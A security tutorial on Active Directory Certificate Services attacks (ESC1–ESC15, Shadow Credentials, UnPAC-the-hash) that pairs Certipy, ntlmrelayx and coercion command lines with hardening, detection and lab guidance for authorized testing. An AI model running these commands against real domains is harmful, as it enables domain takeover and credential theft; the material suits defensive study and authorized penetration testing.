---
title: "Advanced AD — A Complete Guide to AD CS Certificate Attacks"
description: "This post covers the full range of AD CS attacks based on SpecterOps' Certified Pre-Owned — ESC1 through ESC15, Shadow Credentials and PKINIT, and strong certificate mapping (KB5014754)."
tags:
  - ActiveDirectory
  - "AD CS"
  - Certipy
  - PKINIT
  - Hardening
  - OSCP
---

> [!warning] Practice only in authorized environments
> AD CS attacks can **permanently contaminate the issuance logs, CRL, and KRA of a production PKI**, and every certificate issued becomes a key that **impersonates a user or machine for its entire validity period**. In environments that are not a lab, you must first agree that changes such as modifying templates, toggling the ESC6 flag, or enabling Web Enrollment **leave already-issued certificates valid even after you roll them back**. When testing, record every change and the `requestID`, expiration date, and revocation (CRL) plan for every issued certificate in your report.

> [!summary] ⏱️ 5-Second Key Summary
> - **One-line analogy**: AD CS is a **"corporate ID card issuer"**. If any one of the template, CA flags, or issuance ACL lets "the address field be filled in by the applicant", an attacker gets an ID card with **a different name** on it and walks through the security office (the DC) with that card.
> - **Core principle**: the attacks are combinations of three axes. ① **failure to control inputs in the issuance flow** (SAN injection, arbitrary EKU, issuance on behalf of others) ② **abuse of issuance ACLs** (modifying template/CA objects) ③ **failure to control mapping at authentication time** (weak mapping, EDITF, missing security extension). Since [KB5014754](https://support.microsoft.com/kb/5014754) in 2022, ③ switched to strong mapping and the attack difficulty went up, but the attacks did not disappear entirely.
> - **Easy to miss**: `Enrollee Supplies Subject`, `Manager Approval=Off`, `Any Purpose EKU`, `EDITF_ATTRIBUTESUBJECTALTNAME2`, **Web Enrollment enabled + EPA not set**, and the **"weak mapping" compatibility modes of ESC9/ESC10**. These are easy to miss with hardening checks alone, so you need to survey everything with **certipy find --vulnerable**.
> - **Root measures**: **input control on templates (turn off Enrollee Supplies Subject, Manager Approval, request signing) + hardening EDITF, Web Enrollment, and EPA + keeping KB5014754 strong mapping (`CertificateMappingMethods=0x18`; since the September 2025 update the KDC is fixed at Full Enforcement)**.

The [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|Forced Authentication and Relay]] post briefly covered the "HTTP → AD CS Web Enrollment" path (ESC8). This post ties together **all of ESC1–ESC15**, including that ESC8, plus Shadow Credentials, PKINIT, and UnPAC-the-hash in one flow. For AD's basic authentication, see [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics]].

All commands are generalized with placeholders (`<ca-host>`, `<ca-name>`, `<template>`), the example domain is `corp.local`, and IPs are `10.0.0.0/24`. **This PC cannot run an AD CS lab, so the tool options and syntax were verified against official READMEs and KBs, but the execution results themselves are unverified.** Reproduce them in the public labs in the "Lab environments" section below.

---

## AD CS attack summary at a glance

| Technique | Requirements | What you gain | Defense point to cut |
|---|---|---|---|
| **ESC1** | Template: Client Authentication EKU + Enrollee Supplies Subject + enrollment rights, **Manager Approval off, request signing 0** | Valid certificate for an arbitrary user name | Turn off Enrollee Supplies Subject, Manager Approval |
| **ESC2** | Template: Any Purpose EKU or no EKU + enrollment rights | Certificate for any purpose (impersonating a SubCA, etc.) | Make the EKU specific, such as Client Auth |
| **ESC3** | Enrollment Agent template enrollment rights + a target template that can be issued on behalf of others | Issuance on behalf of an arbitrary user | Restrict on-behalf-of targets with Enrollment Agent Restrictions |
| **ESC4** | **Write ACE** on the template object | Modify the template into an ESC1 shape, then issue | Remove `Authenticated Users` write from the template ACL |
| **ESC5** | **Write** on the CA / pKIEnrollmentService object or the CA host itself | CA configuration tampering, full issuance control | Harden Tier-0 AD object and CA server ACLs |
| **ESC6** | CA `EDITF_ATTRIBUTESUBJECTALTNAME2` flag ON | Inject SAN as a request attribute for any template | Disable EDITF, apply 5014754 |
| **ESC7** | **ManageCA** or **ManageCertificates** ACE on the CA | Toggle flags, re-approve failed requests, approve your own issuance | Separate CA roles, harden ACLs |
| **ESC8** | Web Enrollment active + EPA not applied → NTLM relay | Certificate in the name of a victim machine or user | Remove Web Enrollment, EPA = Required |
| **ESC9** | Target template has a **security extension not included (`CT_FLAG_NO_SECURITY_EXTENSION`)** setting + weak mapping compatibility mode | Change UPN → log in as another account | Enforce KB5014754 strong mapping |
| **ESC10** | DC's **weak certificate mapping compatibility** (weak mapping bits such as UPN in `CertificateMappingMethods`) | Impersonate a target user by manipulating UPN | Remove weak mapping bits from `CertificateMappingMethods` |
| **ESC11** | ICPR RPC endpoint accepts NTLM **without EPA** | Issue without Web Enrollment via RPC relay | Turn on the `IF_ENFORCEENCRYPTICERTREQUEST` flag |
| **ESC13** | Template's **Issuance Policy OID** is linked to a security group | Authenticate as if an enrollable user **holds that group's privileges** | Review OID→group links, connect only least-privilege groups |
| **ESC14** | **Write** on the target object's `altSecurityIdentities` + weak mapping | Map an arbitrary certificate to a specific user | Minimize `altSecurityIdentities` write ACEs, strong mapping |
| **ESC15 (EKUwu)** | **Schema v1** template + enrollment rights, able to manipulate Application Policies | **Add an arbitrary EKU** via Application Policies in the CSR | Disable and replace v1 templates |

> [!important] Don't just look at the numbers — group them by "flow"
> Attack chains are usually combinations of **"what you get issued with (ESC1, 2, 4, 6, 15) × how you get issued (ESC3, 7, 8, 11) × how you authenticate after issuance (ESC9, 10, 13, 14) × Shadow Credentials/UnPAC-the-hash"**. Each ESC is not an independent bug but **a control failure that arises at a different stage of the issuance pipeline**.

---

## 1. AD CS components and enumeration

### 1.1 Components

| Object / setting | LDAP location | Role |
|---|---|---|
| **Enterprise CA** | `CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,...` + `pKIEnrollmentService` object | CA that can issue templates (IssueTemplates attribute) |
| **Certificate Template** | `pKICertificateTemplate` under `CN=Certificate Templates,CN=Public Key Services,...` | Issuance rules (EKU, SAN input, enrollment ACL, Manager Approval, signature requirements) |
| **AIA / CDP** | `CN=AIA`, `CN=CDP,CN=Public Key Services,...` | Distribution points for chains and revocation |
| **Web Enrollment** | IIS site `/certsrv` | HTTP(S)-based manual requests (ESC8) |
| **ICPR RPC** | `IcertPassage` interface, `cert` named pipe | Native RPC issuance (ESC11) |
| **NDES** | `/certsrv/mscep` | SCEP-based mobile issuance |

### 1.2 Enumeration — certipy find

[Certipy](https://github.com/ly4k/Certipy) is an integrated AD CS enumeration and attack tool (the original is [`zer1t0/Certipy`](https://github.com/zer1t0/Certipy), and current maintenance is the `ly4k/Certipy` fork). Install with `pipx install certipy-ad`.

```bash
# The most-used one-liner: collect all CAs and templates + highlight only vulnerable templates
certipy find -u <user>@corp.local -p '<pw>' -dc-ip 10.0.0.10 \
  -vulnerable -enabled -stdout

# JSON/ZIP format for uploading results to BloodHound
certipy find -u <user>@corp.local -p '<pw>' -dc-ip 10.0.0.10 \
  -vulnerable -enabled -bloodhound

# When only LDAPS is open (the DC requires LDAP Signing)
certipy find -u <user>@corp.local -p '<pw>' -dc-ip 10.0.0.10 \
  -vulnerable -ldap-channel-binding -scheme ldaps
```

Key options:

| Option | Meaning |
|---|---|
| `-vulnerable` | Show only templates and CAs that pass the **known conditions** for each ESC |
| `-enabled` | Only templates the CA can actually issue |
| `-stdout` / `-text` | Text summary / `-json` / `-bloodhound` | Output format |
| `-dc-ip`, `-dc-host` | Specify the DC — **specifying the exact DC matters** in a multi-domain Forest |
| `-scheme ldaps` | Query only over port 636 (when LDAP signing/CBT is required) |
| `-hashes :<NT>` | Enumerate with Pass-the-Hash |
| `-k -no-pass` | Enumerate with a Kerberos ticket (CCACHE) |

The vulnerable template section shows ESC1, ESC2, ESC3, ESC4, ESC6, ESC9, ESC10, ESC13, ESC15, and others as individual buckets. **Being absent from the "vulnerable" list does not mean you are safe** — there are items where certipy cannot perfectly check every condition (especially the ESC5 and ESC14 ACL chains), so you need a step to manually re-review the `find` results.

- Sources: [Certipy ly4k official README](https://github.com/ly4k/Certipy), [SpecterOps — Certified Pre-Owned (whitepaper)](https://posts.specterops.io/certified-pre-owned-d95910965cd2)

---

## 2. ESC1–ESC8 step by step

### 2.1 ESC1 — Enrollee Supplies Subject + Client Auth

**Principle**: The template allows "the requester to freely specify Subject/SAN" (`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`), the EKU includes **Client Authentication** (`1.3.6.1.5.5.7.3.2`) or Smart Card Logon or Any Purpose, and if the attacker has enrollment rights, they can **make a request with a SAN bearing a different user name**. It is issued immediately only if Manager Approval is off and the request signature count (`msPKI-RA-Signature`) is 0.

**Conditions that make it work**:
- `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bit ON in `msPKI-Certificate-Name-Flag`
- One of Client Authentication / PKINIT Client Auth / Smart Card Logon / Any Purpose in the EKU
- Attacker included in the enrollment ACL
- `CT_FLAG_PEND_ALL_REQUESTS` (Manager Approval) OFF in `mspki-enrollment-flag`
- `msPKI-RA-Signature = 0`

**Commands**:

```bash
# Request a certificate with an arbitrary UPN (administrator)
certipy req -u <user>@corp.local -p '<pw>' \
  -ca <ca-name> -template <vuln-template> \
  -upn administrator@corp.local -dc-ip 10.0.0.10

# Use the resulting .pfx for PKINIT → TGT → NT hash
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.10
```

Key options for `certipy req`:

| Option | Meaning |
|---|---|
| `-ca` | **CA name** (e.g., `CORP-CA`, `pKIEnrollmentService.cn`). Not the DNS host name |
| `-template` | The template's CN (e.g., `User`, `VulnerableTemplate`) |
| `-upn` | UPN in the SAN (the core of ESC1) |
| `-dns` | DNS name in the SAN (when targeting a machine account) |
| `-sid` | **Countermeasure for KB5014754** — inserts the SID that goes into `szOID_NTDS_CA_SECURITY_EXT` into the SAN |
| `-application-policies` | ESC15 only — manipulates Application Policies |
| `-out` | Save path |

**Defense**: Turn off the template property **"Supply in the request" (Build from this AD info)**, turn on Manager Approval, signature requirement count ≥ 1, minimize the enrollment ACL.

### 2.2 ESC2 — Any Purpose EKU

**Principle**: If the EKU is `Any Purpose` (`2.5.29.37.0`) or the EKU extension is empty altogether, that certificate **can be used for any purpose — client authentication, code signing, impersonating a subordinate CA, etc.** With that certificate, an attacker can impersonate a user or impersonate a trusted subordinate CA.

**Conditions**: `pKIExtendedKeyUsage` contains `2.5.29.37.0` or is empty. The rest are the same enrollment and approval conditions as ESC1.

**Commands**: Use the same `certipy req` as ESC1; the Subject may be left empty, and after obtaining it, carry out impersonation attacks with that certificate.

**Defense**: Forbid `Any Purpose`; specify the EKU concretely for the intended use.

### 2.3 ESC3 — Enrollment Agent

**Principle**: A user with enrollment rights on the Enrollment Agent template (EKU = `Certificate Request Agent` = `1.3.6.1.4.1.311.20.2.1`) can **request a certificate on behalf of another user**. If Enrollment Agent Restrictions are absent or broad, issuance on behalf of an arbitrary user is possible.

**Conditions**:
- Certificate Request Agent in the target template's EKU
- The target CA's "Enrollment Agents" restriction is **"Do not restrict enrollment agents"** or a list that includes the attacker
- Issuance allowed for the **regular user template (e.g., `User`)** that will be issued on behalf of others

**Commands**:

```bash
# Step 1: Issue an Enrollment Agent certificate for the attacker themselves
certipy req -u <user>@corp.local -p '<pw>' \
  -ca <ca-name> -template EnrollmentAgent -dc-ip 10.0.0.10

# Step 2: With that certificate, issue a User template on behalf of administrator
certipy req -u <user>@corp.local -p '<pw>' \
  -ca <ca-name> -template User \
  -on-behalf-of 'corp\administrator' -pfx <attacker>.pfx \
  -dc-ip 10.0.0.10
```

`-on-behalf-of` is the key. PKINIT authentication with the resulting `.pfx` → admin session.

**Defense**: Turn on the Enrollment Agents restriction in the CA properties and **whitelist the templates and target groups that may be impersonated**. If possible, do not use the Enrollment Agent feature at all.

### 2.4 ESC4 — Write ACE on the template object

**Principle**: The template itself is a `pKICertificateTemplate` object in LDAP, and if any one of **WriteDACL / WriteOwner / GenericWrite / WriteProperty** is present, the attacker **modifies the template into an ESC1 shape**, issues, and then restores it.

**Conditions**: A write ACE for the attacker or a group the attacker belongs to in the template object's ACL.

**Commands**:

```bash
# Save the state before the attack
certipy template -u <user>@corp.local -p '<pw>' \
  -template <target-template> -save-old -dc-ip 10.0.0.10

# Modify into an ESC1 shape (Enrollee Supplies Subject + Manager Approval off, etc.)
certipy template -u <user>@corp.local -p '<pw>' \
  -template <target-template> -write-default-configuration -dc-ip 10.0.0.10

# Issue → certipy req (same as ESC1)
# After issuance is complete, always restore
certipy template -u <user>@corp.local -p '<pw>' \
  -template <target-template> -configuration <target>_old.json -dc-ip 10.0.0.10
```

**Defense**: Remove `Authenticated Users` write from the template ACL, audit changes (Event ID 4662 — writes to the `pKICertificateTemplate` object).

### 2.5 ESC5 — CA/AD object ACL

**Principle**: If ESC4 was about templates, ESC5 is about **dangerous ACLs on the CA object, the Enrollment Services container, the AIA/CDP containers, the pKIEnrollmentService object, and the CA server host itself**. Local admin rights on the CA server or write rights to Tier-0 objects lead to full PKI takeover.

**Defense**: Tier-0 separation, minimize the PKI operator group, treat the CA server as Tier-0.

### 2.6 ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2

**Principle**: If the `EDITF_ATTRIBUTESUBJECTALTNAME2` (`0x40000`) bit is set in the CA registry's `EditFlags`, **the SAN can be injected as a request attribute (the Attribute section of the CSR) for any template**. Unlike ESC1, the template does not need to allow Enrollee Supplies Subject.

**Check**:

```bash
certipy find ... | grep -i EDITF
# or
certutil -config '<ca-host>\<ca-name>' -getreg ca\EditFlags
```

**Attack**:

```bash
certipy req -u <user>@corp.local -p '<pw>' \
  -ca <ca-name> -template User \
  -upn administrator@corp.local -dc-ip 10.0.0.10
# The template itself does not need to satisfy ESC1 conditions — the CA still accepts the SAN
```

**Defense**: Disable EDITF — `certutil -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2 && net stop certsvc && net start certsvc`. **The flag to turn off first**, together with KB5014754 strong mapping.

### 2.7 ESC7 — ManageCA / ManageCertificates

**Principle**: In the CA's role separation, a user holding the **ManageCA** (manage CA configuration) or **ManageCertificates** (approve/deny requests) ACE can turn on the ESC6 flag, approve failed requests, or use the Officer role to issue a certificate to themselves. ManageCA is effectively CA-administrator-level privilege.

**Check and attack**:

```bash
# certipy supports ESC7 attacks through the ca subcommand
certipy ca -u <user>@corp.local -p '<pw>' \
  -ca <ca-name> -list-officers
certipy ca -u <user>@corp.local -p '<pw>' \
  -ca <ca-name> -enable-template SubCA  # e.g., make a disabled template issuable
certipy ca -u <user>@corp.local -p '<pw>' \
  -ca <ca-name> -issue-request <request-id>   # approve a failed request
```

**Defense**: Keep ManageCA/ManageCertificates ACEs for the PKI operations team only, and **separate the dedicated PKI admin account in the Tier-0 model**.

### 2.8 ESC8 — HTTP Web Enrollment NTLM relay

**Principle**: Web Enrollment (`/certsrv`) accepts NTLM authentication by default. The attacker drives the NTLM authentication of a victim machine account — through coercion or poisoning — to the attacker host, and the attacker **relays it as-is to `certfnsh.asp`** to obtain **a valid certificate in the name of the victim machine**.

**Chain**: PetitPotam → ntlmrelayx `--adcs` → certificate → PKINIT → UnPAC-the-hash.

```bash
# Terminal 1: receive the relay (--adcs mode)
impacket-ntlmrelayx -t http://<ca-host>/certsrv/certfnsh.asp \
  --adcs --template Machine

# Terminal 2: force the DC machine account to authenticate to the attacker
coercer coerce -u <user> -p '<pw>' -d corp.local \
  -t 10.0.0.10 -l <attacker-ip>  # or PetitPotam.py

# Save the received Base64 certificate, then PKINIT
certipy auth -pfx dc01.pfx -dc-ip 10.0.0.10
```

**Defense**:
1. Safest: **remove the Web Enrollment role service**.
2. If it must stay: IIS site **authentication method Kerberos only** + **EPA = Required** + enforce HTTPS. Apply [KB5014754](https://support.microsoft.com/kb/5014754).
3. **Block NTLM authentication to the DC entirely** upstream (apply `Restrict NTLM: Deny all accounts` conditionally).

For the full coercion picture, see [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|Advanced AD — Understanding and Defending Against Forced Authentication and Relay]].

- Sources: [Certified Pre-Owned whitepaper v1.1 (SpecterOps)](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), [Microsoft — EDITF](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/dc65a4ee-8ac7-4bc5-a7ec-db9eef3a0a21)

---

## 3. ESC9–ESC15 — key points and conditions

If ESC1–ESC8 were problems at the **issuance stage**, ESC9–ESC15 are follow-up research mostly found at the **authentication mapping stage** and in **new paths through the issuance flow**.

### 3.1 ESC9 — `CT_FLAG_NO_SECURITY_EXTENSION`

**Principle**: Since KB5014754, Windows verifies user mapping by looking at the **`szOID_NTDS_CA_SECURITY_EXT`** (the extension that carries the SID) inserted into the certificate. If the template has the `CT_FLAG_NO_SECURITY_EXTENSION` bit turned on, the CA **does not insert this extension**. If the DC is in **"compatibility" or "disabled" mapping mode**, an attacker can change their own UPN to `administrator` and still pass.

**Conditions**:
- Template `msPKI-Enrollment-Flag` has `CT_FLAG_NO_SECURITY_EXTENSION`
- DC `StrongCertificateBindingEnforcement = 0 or 1`
- Attacker has write permission to their own `userPrincipalName` (ACL or GenericWrite)

### 3.2 ESC10 — weak mapping compatibility mode

**Principle**: If the DC registry `HKLM\System\CurrentControlSet\Control\SecurityProviders\Schannel\CertificateMappingMethods` **allows weak mapping (Subject/Issuer=0x1, Issuer=0x2, UPN=0x4)**, mapping happens even without the security extension. **Unlike ESC9, this is a DC configuration problem, not a template problem**. Combined with `StrongCertificateBindingEnforcement = 0` (disabled), the attack becomes easy.

**Check**:

```powershell
# On the DC
Get-ItemProperty 'HKLM:\System\CurrentControlSet\Control\SecurityProviders\Schannel' |
  Select CertificateMappingMethods
Get-ItemProperty 'HKLM:\System\CurrentControlSet\Services\Kdc' |
  Select StrongCertificateBindingEnforcement
```

### 3.3 ESC11 — ICPR RPC relay

**Principle**: Issuance is also possible through **native ICPR RPC (`ICertPassage::CertServerRequest`)** rather than Web Enrollment, and if `IF_ENFORCEENCRYPTICERTREQUEST` is turned off in the CA registry's `InterfaceFlags`, **it accepts NTLM without EPA**. The attacker relays at the RPC level, similar to ESC8. Related to Compass Security's 2022 `certipy relay` improvements.

**Check**: `certutil -config '<ca-host>\<ca-name>' -getreg CA\InterfaceFlags`.

**Attack**: `certipy relay -target rpc://<ca-host> -template Machine` (option names differ by certipy version, so check the official README).

### 3.4 ESC13 — Issuance Policy OID group link

**Principle**: Since Windows Server 2012, you can **link an Issuance Policy OID to an AD group** (msDS-OIDToGroupLink). If a template issues a certificate that includes that OID, that user is **authenticated to Kerberos as if a member of that group**. If an enrollable template is connected to a Tier-0 group, this is effectively escalation into that group.

**Check**: The ESC13 section of `certipy find`, or the `IssuancePolicy` node in BloodHound CE.

### 3.5 ESC14 — writing `altSecurityIdentities`

**Principle**: The `altSecurityIdentities` attribute of an AD user/machine object **maps an arbitrary certificate Subject/Issuer to that account**. If there is a write ACE on this attribute, the attacker maps a certificate they hold (from any CA) to the victim account. It is easier if the DC has weak mapping compatibility, and it also works in strong mapping mode if a specific format is satisfied.

**Defense**: Minimize Write permission on `altSecurityIdentities` (Tier-0 ACL hardening), strong mapping mode.

### 3.6 ESC15 — "EKUwu" (CVE-2024-49019)

**Principle**: Legacy templates such as `User` in **Schema version 1** reflect the **Application Policies (`1.3.6.1.4.1.311.21.10`)** inside the CSR directly into the extensions. If the attacker puts `Application Policies = Client Authentication` in the CSR, **the effective EKU becomes Client Auth** even if the template does not provide a Client Auth EKU. This is an attack published in 2024; apply the Windows updates that include the patch + stop using v1 templates.

**Attack**:

```bash
certipy req -u <user>@corp.local -p '<pw>' \
  -ca <ca-name> -template WebServer \
  -application-policies 'Client Authentication' \
  -upn administrator@corp.local -dc-ip 10.0.0.10
```

**Defense**: Replace all Schema v1 templates with v2 or higher, or stop issuing them. Apply monthly security updates. Whether v1 templates are in use is reported by `certipy find`.

- Sources: [SpecterOps — Certified Pre-Owned Addendum](https://posts.specterops.io/adcs-esc-attacks-a-comprehensive-look-c7c5e0f2f0b4), [Microsoft — KB5014754](https://support.microsoft.com/kb/5014754), [Oliver Lyak — ESC9/ESC10](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7), [TrustedSec — EKUwu(ESC15)](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)

---

## 4. Shadow Credentials, PKINIT, and UnPAC-the-hash

### 4.1 Shadow Credentials — `msDS-KeyCredentialLink`

**Principle**: If an attacker puts a public key into the `msDS-KeyCredentialLink` attribute — which exists to support Windows Hello — **PKINIT authentication becomes possible with the private key matching that public key**. This is a way to log in to a victim account quietly without resetting the password, and Shadow Credentials **works with just one write ACE**.

**Conditions**:
- **Write permission** on the victim object's `msDS-KeyCredentialLink` (RBCD/GenericAll/
  AddKeyCredentialLink ACE, etc.)
- DC supports PKINIT (default since 2008)

**Commands**:

```bash
# certipy supports adding the keyCredentialLink and PKINIT authentication in one flow
certipy shadow -u <attacker>@corp.local -p '<pw>' \
  -account <victim-user> -dc-ip 10.0.0.10 -action add
# On success it automatically does PKINIT → TGT → NT hash extraction (-action auto for the full chain)

# Restore
certipy shadow -u <attacker>@corp.local -p '<pw>' \
  -account <victim-user> -dc-ip 10.0.0.10 -action clear
```

**Defense**: Restrict write ACEs on `msDS-KeyCredentialLink` of machine and user objects to **Key Admins,
Enterprise Key Admins, and the object itself**. Monitor continuously with BloodHound's
`AddKeyCredentialLink` edge.

### 4.2 PKINIT flow

```mermaid
sequenceDiagram
    participant A as Attacker (holds private key)
    participant K as DC (KDC)
    A->>K: AS-REQ with PA-PK-AS-REQ (clientCertificate)
    K-->>A: AS-REP with PA-PK-AS-REP (TGT + Kerberos session key encrypted with the attacker's public key)
    A->>K: TGS-REQ ... (normal Kerberos flow)
```

certipy auth performs PKINIT and, **if the NTLM hash is included in the PAC of the AS-REP, it prints it as-is**. This is **UnPAC-the-hash**.

```bash
certipy auth -pfx victim.pfx -dc-ip 10.0.0.10
# Example output:
# [*] Got hash for 'victim@corp.local': aad3b435b51404eeaad3b435b51404ee:<NT>
```

If it is a machine account PFX, the next step continues into DCSync and beyond with that machine's NT hash.

### 4.3 Impact of KB5014754

- In **strong mapping mode** (`StrongCertificateBindingEnforcement = 2`), the mapping right
  before UnPAC-the-hash may be refused. Attackers try to bypass this by **inserting the SID extension
  directly** into the CSR with `-sid <S-1-5-21-...>`. This path only works when the attacker
  **knows the victim object's `objectSID`**, and the template has `CT_FLAG_NO_SECURITY_EXTENSION`
  or the CA can strip that extension.
- Fully disabled (0) is forbidden, compatibility mode (1) is only **temporary for auditing and migration**,
  and aim for strong mode (2). From the September 2025
  security update on, this registry key is no longer supported and only strong mode applies.

- Sources: [Elad Shamir — original Shadow Credentials paper](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ec), [dirkjanm — PKINIT · UnPAC-the-hash](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/), [Microsoft — KB5014754](https://support.microsoft.com/kb/5014754)

---

## 5. Common error table

Organized around the mistakes most often hit on HTB "Escape"-type machines.

| Symptom | Cause | Fix |
|---|---|---|
| `[-] Could not find enrollment service` | `-ca` given the **DNS hostname instead of the CA name** | Copy the `CA Name` at the top of `certipy find`. Example: `-ca CORP-CA` (DNS is `CA01.corp.local`) |
| `[-] Could not find any certificate templates` | `-template` typo, or the CA has issuance of that template disabled | Copy the exact CN from the `Enabled Templates` section of the `certipy find` results |
| `UNSUPPORTED_CERT_TYPE` | Template Schema/EKU does not match the request algorithm (e.g. `-application-policies` on a v1 template) | Check version/EKU; if it is an ESC15 attack, re-check whether the template is v1 |
| `KDC_ERR_CERTIFICATE_MISMATCH` | No security extension under KB5014754 strong mapping | Request with the SID included via the `-sid` option, or check the template's `CT_FLAG_NO_SECURITY_EXTENSION` |
| `KDC_ERR_CLIENT_NOT_TRUSTED` | Issuance chain not in the DC's NTAuth store (non-Enterprise CA) | Issue from an Enterprise CA or register in NTAuth (a good control from the defense side) |
| `clock skew too great` | Time difference between attacker host and DC > 5 minutes | Sync with `ntpdate -q <dc>` / `rdate` |
| `[-] The authentication context was wrong` | Template EKU in ntlmrelayx `--adcs` is not Client Auth | Specify a template meeting ESC1 conditions, or a `Machine`/`User` template |
| `[-] The user does not have permission to request a certificate` | Attacker not in the enrollment ACL | Explore other templates; check for templates whose ACL can be modified via ESC4 |
| `KRB_AP_ERR_MODIFIED` on PKINIT | SPN/time/TLS hostname mismatch | Specify `-dc-host` with the DC FQDN, sync the clock |
| After `certipy template -write-default-configuration`, issuance fails and restore also fails | Overwrote before saving | **Always back up first with `-save-old` → modify → issue → restore with `-configuration <old>.json`** |

---

## 6. Defense and hardening — both the issuance and mapping axes

### 6.1 Template level

| Check | Why |
|---|---|
| **Turn off Enrollee Supplies Subject (Build from AD info)** | The core of blocking ESC1 |
| **Turn on Manager Approval or request signing ≥ 1** | Blocks ESC1 and ESC6 with human review |
| **Specify EKU concretely, such as Client Auth; forbid Any Purpose** | Blocks ESC2 |
| **Restrict who an Enrollment Agent template can issue for** | Blocks ESC3 |
| **Remove `Authenticated Users` write from the template ACL** | Blocks ESC4 |
| **Disable `CT_FLAG_NO_SECURITY_EXTENSION`** | Blocks ESC9 |
| **Retire Schema v1 templates** | Blocks ESC15 (EKUwu) |

### 6.2 CA level

| Check | Command/location |
|---|---|
| **Disable EDITF_ATTRIBUTESUBJECTALTNAME2 (ESC6)** | `certutil -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2 && net stop certsvc && net start certsvc` |
| **Enforce ICPR EPA (ESC11)** | `certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST` |
| **Minimize ManageCA / ManageCertificates ACEs (ESC7)** | pkiview.msc / Security tab of `Certification Authority` |
| **Remove the Web Enrollment role service or set EPA = Required (ESC8)** | Server Manager → Role Services, IIS `Extended Protection = Required` |

### 6.3 DC (KDC) level — KB5014754

```powershell
# Enforce strong mapping on the DC (2 = Full enforcement; only meaningful before the September 2025 update)
Set-ItemProperty 'HKLM:\System\CurrentControlSet\Services\Kdc' `
  -Name StrongCertificateBindingEnforcement -Value 2 -Type DWord

# Remove the weak Schannel mapping bits (allow strong mappings only)
Set-ItemProperty 'HKLM:\System\CurrentControlSet\Control\SecurityProviders\Schannel' `
  -Name CertificateMappingMethods -Value 0x18 -Type DWord
# 0x18 = 0x8 (S4U2Self) + 0x10 (S4U2Self explicit), the current default
# Weak bits: 0x1 (Subject/Issuer), 0x2 (Issuer), 0x4 (UPN) — check the official guide (KB5014754)
```

**Caution**: Do not jump straight from compatibility mode (1) to Full (2). In `CompatibilityMode`,
find certificates using weak mapping through **audit events (Event ID 39, 40, 41 —
`Microsoft-Windows-Kerberos-Key-Distribution-Center`)**, **fix those issuance chains first**,
then switch over.

### 6.4 ADIDNS and Tier-0 ACL

Treat CA servers as **Tier-0**. The CA host's local administrators, the CA service account,
and the PKI operator group must all be protected at DA/EA level. Also consider including the CA operator group
in the `AdminSDHolder` protected groups.

- Sources: [Microsoft — KB5014754 deployment guide](https://support.microsoft.com/kb/5014754), [Microsoft — AD CS security best practices](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/)

---

## 7. Detection — on both the issuance and authentication sides

| Event ID | Source | Meaning |
|---|---|---|
| 4886 | `Microsoft-Windows-CertificationAuthority` | Request received |
| 4887 | Same as above | Issuance succeeded — includes SAN, template, requester |
| 4888 | Same as above | Issuance denied |
| 4889–4898 | Same as above | CA configuration change (including EDITF) |
| 4662 | Security (DC) | AD object write — `pKICertificateTemplate` or `msDS-KeyCredentialLink` |
| 39 / 40 / 41 | `Microsoft-Windows-Kerberos-Key-Distribution-Center` | KB5014754 compatibility mode mapping audit |
| 4768 | Security (DC) | AS-REQ (TGT issuance) — the **`Certificate Information` field** indicates whether it is PKINIT |

**Issuance-side detection points**:
- `certipy req` pattern: **different UPNs/SANs requested in a short time** from the same source
  indicate possible template abuse.
- If the EDITF flag is toggled during runtime, it is an attack in progress via ESC7.

**Authentication-side detection**:
- A non-interactive machine account UnPACs `administrator` via PKINIT — correlate 4768 + 4624.
- `msDS-KeyCredentialLink` writes by anonymous/low-privilege users (4662) — Shadow Credentials.

### 7.1 BloodHound CE queries

```cypher
// Find templates meeting ESC1 conditions
MATCH (t:CertTemplate)
WHERE t.enrolleesuppliessubject = true
  AND t.authenticationenabled = true
  AND t.enrolleeonbehalfof = false
  AND t.requiresmanagerapproval = false
RETURN t.name LIMIT 25

// Shadow Credentials-capable paths for each user
MATCH p=(a)-[:AddKeyCredentialLink|GenericAll|GenericWrite|Owns]->(t:User)
RETURN p LIMIT 25
```

BloodHound CE's AD CS data collection uses [`SharpHound`'s `--collectioningroup All` + Certipy's `-bloodhound`](https://support.bloodhoundenterprise.io/hc/en-us/articles/17322357790107)
together.

- Sources: [Microsoft — CA audit events](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/), [Microsoft — KB5014754 audit event IDs 39/40/41](https://support.microsoft.com/kb/5014754), [Certipy ly4k README](https://github.com/ly4k/Certipy)

---

## 8. Lab environments (public labs)

| Environment | Techniques covered | Official documentation |
|---|---|---|
| [GOAD — "SEVENKINGDOMS" ESC scenario](https://orange-cyberdefense.github.io/GOAD/) | ESC1, ESC6, ESC8 (Web Enrollment + PetitPotam) | ADCS section of the GOAD README |
| [GOAD-Light](https://github.com/Orange-Cyberdefense/GOAD) | Reduced version, ESC1/ESC8 basic paths | Same as above |
| [HTB — Escape (retired)](https://www.hackthebox.com/machines/Escape) | ESC1 (`UserAuthentication` template variant) + MSSQL pivot | HTB official Writeups |
| [HTB — Authority (retired)](https://www.hackthebox.com/machines/Authority) | Ansible vault + ADCS ESC chain | Same as above |
| [HTB — Certified (retired)](https://www.hackthebox.com/machines/Certified) | Shadow Credentials + ESC9-like chain | Same as above |
